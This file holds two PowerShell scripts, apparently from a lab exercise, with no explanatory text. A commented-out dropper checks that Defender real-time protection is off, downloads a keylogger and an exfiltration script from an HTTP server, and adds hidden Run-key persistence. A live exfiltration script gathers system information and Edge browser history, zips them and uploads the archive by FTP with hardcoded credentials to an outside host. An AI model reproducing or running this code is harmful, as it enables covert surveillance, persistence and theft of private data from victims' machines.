## Dropper.ps1
```
## if (Get-MpComputerStatus | Where-Object{$_.RealTimeProtectionEnabled -like 'False'}) {
##     Invoke-WebRequest -URI http://192.168.234.137:8000/Keylogger.ps1 -OutFile c:\Windows\temp\Keylogger.ps1;
##     Invoke-WebRequest -URI http://192.168.234.137:8000/exfil.ps1 -OutFile c:\Windows\temp\Exfil.ps1;
##     REG ADD "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /V "KeyLogger" /t REG_SZ /F /D "powershell.exe -WindowStyle Hidden -File C:\Windows\Temp\Keylogger.ps1"
##     REG ADD "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /V "Exfil" /t REG_SZ /F /D "powershell.exe -WindowStyle Hidden -File C:\Windows\Temp\Exfil.ps1"
## }
```

## exfil.ps1
```
Start-Sleep -Seconds 5
systeminfo > C:\Windows\Temp\exfil\sysinfo.txt
$browser_history_file_path = "C:\Users\" + $Env:UserName  + "\AppData\Local\Microsoft\Edge\User Data\Default\history"
cp $browser_history_file_path C:\Windows\Temp\exfil
Compress-Archive -LiteralPath C:\Windows\Temp\exfil -DestinationPath C:\Windows\Temp\exfil.zip
$client = New-Object System.Net.WebClient
$client.Credentials = New-Object System.Net.NetworkCredential("ben", "benny")
$client.UploadFile("ftp://192.168.234.137/exfil.zip","C:\Windows\Temp\exfil.zip")
```